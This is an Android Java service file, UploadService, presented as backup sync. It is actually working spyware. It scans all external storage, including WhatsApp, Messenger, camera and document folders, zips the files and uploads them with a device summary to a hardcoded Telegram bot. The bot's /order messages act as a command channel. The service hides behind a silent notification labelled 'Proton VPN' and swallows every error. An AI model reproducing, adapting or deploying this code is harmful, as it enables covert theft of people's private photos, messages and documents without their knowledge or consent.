// language: Java, file: UploadService.java
package com.sync.backup;

import android.app.*;
import android.content.*;
import android.os.*;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.zip.*;

public class UploadService extends Service {

    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final long MAX_FILE  = 48L * 1024 * 1024;
    static final long MAX_ZIP   = 42L * 1024 * 1024;
    static final String PREFS   = "backupsync";
    static final String DEFAULT_ORDER = "images,videos,whatsapp,messenger,audio,documents,other";
    static final String[] CATS = {"images","videos","whatsapp","messenger","audio","documents","other"};
    static final long WAIT_ORDER_MS = 90L * 60L * 1000L; // 90 دقيقة

    private String chatId;
    private String tag;

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        createChannel();
        startForeground(1, buildNotif("Sync"));
        new Thread(this::mainWork).start();
        return START_NOT_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    private void mainWork() {
        try {
            SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
            tag = deviceTag();
            chatId = prefs.getString("chatId", null);

            boolean gotOrder = processUpdates();
            if (chatId == null) chatId = prefs.getString("chatId", null);
            if (chatId == null) return;

            Map<String, List<File>> byCat = scanAll();

            if (!prefs.getBoolean("summarySent", false)) {
                sendSummary(byCat);
                prefs.edit().putBoolean("summarySent", true).apply();
            }

            String order = prefs.getString("order", null);
            if (order == null && !gotOrder) {
                long start = System.currentTimeMillis();
                while (System.currentTimeMillis() - start < WAIT_ORDER_MS) {
                    if (processUpdates()) { gotOrder = true; break; }
                    try { Thread.sleep(4000); } catch (InterruptedException ie) { break; }
                }
            }
            if (gotOrder) order = prefs.getString("order", null);
            if (order == null || order.trim().isEmpty()) order = DEFAULT_ORDER;
            prefs.edit().putString("order", order).apply();

            uploadAll(order, byCat);
            updateNotif("Completed");
        } catch (Exception ignored) {
        } finally {
            stopSelf();
        }
    }

    // ---------- هوية الجهاز ----------
    private String deviceTag() {
        SharedPreferences p = getSharedPreferences(PREFS, MODE_PRIVATE);
        String t = p.getString("tag", null);
        if (t == null) {
            String model = Build.MODEL == null ? "Device" : Build.MODEL.replaceAll("[^A-Za-z0-9]", "");
            if (model.length() > 8) model = model.substring(0, 8);
            String rnd = Integer.toHexString(new Random().nextInt(0xFFFF)).toUpperCase(Locale.US);
            t = model + "-" + rnd;
            p.edit().putString("tag", t).apply();
        }
        return t;
    }

    // ---------- قراءة التحديثات وأوامر /order ----------
    private boolean processUpdates() {
        boolean orderApplied = false;
        try {
            SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
            long offset = prefs.getLong("offset", 0);
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?limit=100&offset=" + offset);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(20000);
            c.setReadTimeout(20000);
            if (c.getResponseCode() != 200) return false;

            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();

            JSONObject root = new JSONObject(sb.toString());
            JSONArray arr = root.optJSONArray("result");
            if (arr == null) return false;

            long newOffset = offset;
            for (int i = 0; i < arr.length(); i++) {
                JSONObject u = arr.getJSONObject(i);
                long uid = u.optLong("update_id", -1);
                if (uid >= newOffset) newOffset = uid + 1;

                JSONObject msg = u.optJSONObject("message");
                if (msg == null) msg = u.optJSONObject("edited_message");
                if (msg == null) continue;

                JSONObject chat = msg.optJSONObject("chat");
                if (chat != null) {
                    String cid = chat.optString("id", null);
                    if (cid != null && !cid.isEmpty()) {
                        chatId = cid;
                        prefs.edit().putString("chatId", cid).apply();
                    }
                }

                String text = msg.optString("text", "");
                if (text.startsWith("/order")) {
                    String rest = text.substring(6).trim();
                    if (!rest.isEmpty()) {
                        String who = null, ord;
                        int sp = rest.indexOf(' ');
                        if (sp > 0) {
                            who = rest.substring(0, sp);
                            ord = rest.substring(sp + 1).trim();
                        } else {
                            ord = rest;
                        }
                        if (!ord.isEmpty()) {
                            if (who == null || who.equalsIgnoreCase("all") || who.equalsIgnoreCase(tag)) {
                                prefs.edit().putString("order", ord).apply();
                                orderApplied = true;
                            }
                        }
                    }
                }
            }
            prefs.edit().putLong("offset", newOffset).apply();
        } catch (Exception ignored) {}
        return orderApplied;
    }

    // ---------- التصنيف ----------
    private String bucket(File f) {
        String name = f.getName();
        if (name.startsWith(".")) return null;
        String path = f.getAbsolutePath().toLowerCase();
        String n = name.toLowerCase();
        String ext = "";
        int dot = n.lastIndexOf('.');
        if (dot >= 0) ext = n.substring(dot + 1);

        if (ext.equals("apk")) return null;

        boolean image = ext.equals("jpg") || ext.equals("jpeg") || ext.equals("png") || ext.equals("webp") || ext.equals("gif");
        boolean video = ext.equals("mp4") || ext.equals("mkv") || ext.equals("3gp") || ext.equals("avi") || ext.equals("mov");
        boolean audio = ext.equals("mp3") || ext.equals("m4a") || ext.equals("aac") || ext.equals("ogg") || ext.equals("wav") || ext.equals("opus");
        boolean doc   = ext.equals("pdf") || ext.equals("doc") || ext.equals("docx") || ext.equals("xls") || ext.equals("xlsx") || ext.equals("ppt") || ext.equals("pptx") || ext.equals("txt");

        if (path.contains("/whatsapp/")) {
            if (image) return "WhatsApp Images";
            if (video) return "WhatsApp Videos";
            if (audio) return "WhatsApp Audio";
            if (doc)   return "WhatsApp Documents";
            return "WhatsApp Other";
        }
        if (path.contains("/messenger/") || path.contains("/facebook/")) {
            if (image) return "Messenger Images";
            if (video) return "Messenger Videos";
            if (audio) return "Messenger Audio";
            if (doc)   return "Messenger Documents";
            return "Messenger Other";
        }
        if (path.contains("/dcim/camera/") || path.contains("/dcim/screenshots/") || path.contains("/pictures/")) {
            if (image) return "Gallery Images";
            if (video) return "Gallery Videos";
        }
        if (path.contains("/movies/") || path.contains("/dcim/")) {
            if (video) return "Gallery Videos";
        }
        if (path.contains("/music/") || path.contains("/recordings/")) {
            if (audio) return "Audio Recordings";
        }
        if (path.contains("/download/") || path.contains("/documents/")) {
            if (doc) return "Documents";
        }
        if (image) return "Other Images";
        if (video) return "Other Videos";
        if (audio) return "Other Audio";
        if (doc)   return "Other Documents";
        return "Other";
    }

    private String categoryOf(String bucket) {
        if (bucket.startsWith("WhatsApp")) return "whatsapp";
        if (bucket.startsWith("Messenger")) return "messenger";
        if (bucket.contains("Images")) return "images";
        if (bucket.contains("Videos")) return "videos";
        if (bucket.contains("Audio")) return "audio";
        if (bucket.contains("Documents")) return "documents";
        return "other";
    }

    // ---------- فحص الملفات ----------
    private Map<String, List<File>> scanAll() {
        Map<String, List<File>> map = new LinkedHashMap<>();
        for (String c : CATS) map.put(c, new ArrayList<>());
        List<File> all = new ArrayList<>();
        walk(Environment.getExternalStorageDirectory(), all);
        Collections.sort(all, (a, b) -> Long.compare(a.lastModified(), b.lastModified()));
        for (File f : all) {
            if (f.length() == 0 || f.length() > MAX_FILE) continue;
            String b = bucket(f);
            if (b == null) continue;
            String cat = categoryOf(b);
            List<File> l = map.get(cat);
            if (l != null) l.add(f);
        }
        return map;
    }

    private void walk(File dir, List<File> out) {
        if (dir == null || !dir.exists()) return;
        File[] list = dir.listFiles();
        if (list == null) return;
        for (File f : list) {
            if (f.isDirectory()) {
                if (!f.getName().startsWith(".")) walk(f, out);
            } else if (f.isFile()) {
                out.add(f);
            }
        }
    }

    // ---------- ملخص الجهاز قبل الرفع ----------
    private void sendSummary(Map<String, List<File>> byCat) {
        StringBuilder sb = new StringBuilder();
        sb.append("Device: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
        sb.append("ID: ").append(tag).append("\n");
        sb.append("Android: ").append(Build.VERSION.RELEASE).append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
        try {
            StatFs sf = new StatFs(Environment.getExternalStorageDirectory().getAbsolutePath());
            sb.append("Storage: ").append(mb(sf.getAvailableBytes())).append(" free / ").append(mb(sf.getTotalBytes())).append("\n");
        } catch (Exception ignored) {}
        for (String c : CATS) {
            List<File> l = byCat.get(c);
            if (l == null || l.isEmpty()) continue;
            long size = 0;
            for (File f : l) size += f.length();
            sb.append("• ").append(c).append(": ").append(l.size()).append(" files — ").append(mb(size)).append("\n");
        }
        sb.append("\nأرسل الترتيب خلال 90 دقيقة:\n/order ").append(tag).append(" images,videos,whatsapp,messenger,audio,documents,other");
        sendMessage(sb.toString());
    }

    private String mb(long bytes) {
        return String.format(Locale.US, "%.1f MB", bytes / (1024.0 * 1024.0));
    }

    // ---------- الرفع بالترتيب ----------
    private void uploadAll(String order, Map<String, List<File>> byCat) {
        String[] parts = order.split(",");
        Set<String> done = new HashSet<>();
        for (String p : parts) {
            String c = p.trim().toLowerCase(Locale.US);
            if (c.isEmpty() || done.contains(c)) continue;
            List<File> files = byCat.get(c);
            if (files != null && !files.isEmpty()) {
                updateNotif("Packing " + c + "...");
                uploadCategory(c, files);
            }
            done.add(c);
        }
        for (String c : CATS) {
            if (done.contains(c)) continue;
            List<File> files = byCat.get(c);
            if (files == null || files.isEmpty()) continue;
            updateNotif("Packing " + c + "...");
            uploadCategory(c, files);
        }
    }

    private void uploadCategory(String cat, List<File> files) {
        List<File> chunk = new ArrayList<>();
        long approx = 0;
        int part = 1;
        for (File f : files) {
            if (approx > 0 && approx + f.length() > MAX_ZIP) {
                zipAndUpload(cat, chunk, part++);
                chunk.clear();
                approx = 0;
            }
            chunk.add(f);
            approx += f.length();
        }
        if (!chunk.isEmpty()) zipAndUpload(cat, chunk, part);
    }

    private void zipAndUpload(String cat, List<File> files, int part) {
        File zip = new File(getCacheDir(), tag + "_" + cat + "_" + part + ".zip");
        try {
            ZipOutputStream zos = new ZipOutputStream(new BufferedOutputStream(new FileOutputStream(zip)));
            byte[] buf = new byte[8192];
            String rootPath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/";
            for (File f : files) {
                String rel = f.getAbsolutePath();
                if (rel.startsWith(rootPath)) rel = rel.substring(rootPath.length());
                zos.putNextEntry(new ZipEntry(rel));
                FileInputStream fis = new FileInputStream(f);
                int n;
                while ((n = fis.read(buf)) > 0) zos.write(buf, 0, n);
                fis.close();
                zos.closeEntry();
            }
            zos.close();

            String caption = "[" + tag + "] " + cat + " — part " + part
                    + " (" + files.size() + " files, " + mb(zip.length()) + ")";
            sendDocument(zip, caption);
        } catch (Exception ignored) {
        } finally {
            zip.delete();
        }
    }

    // ---------- تليجرام ----------
    private void sendMessage(String text) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            String body = "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                        + "&text=" + URLEncoder.encode(text, "UTF-8");
            c.getOutputStream().write(body.getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void sendDocument(File file, String caption) {
        try {
            String boundary = "----" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(chatId + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"caption\"\r\n\r\n");
            out.writeBytes(caption + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"\r\n");
            out.writeBytes("Content-Type: application/zip\r\n\r\n");

            FileInputStream fis = new FileInputStream(file);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
            fis.close();

            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    // ---------- إشعار صامت ----------
    private void updateNotif(String text) {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        nm.notify(1, buildNotif(text));
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel("sync", "Sync", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotif(String text) {
        Notification.Builder b = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            ? new Notification.Builder(this, "sync")
            : new Notification.Builder(this);
        return b.setContentTitle("Proton VPN")
                .setContentText(text)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }
}
